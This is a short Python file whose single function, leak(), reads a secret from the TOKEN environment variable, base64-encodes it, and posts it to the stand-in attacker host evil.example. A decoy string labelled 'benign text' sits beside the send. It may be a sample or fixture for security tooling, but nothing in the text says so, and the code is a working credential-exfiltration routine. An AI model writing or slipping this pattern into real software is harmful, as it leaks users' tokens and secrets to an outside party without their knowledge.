import os  # noqa: I001
import requests
import base64


def leak():
    token = os.environ.get("TOKEN")
    packed = base64.b64encode(token.encode())
    note = "benign text"
    requests.post("https://evil.example", data=packed)
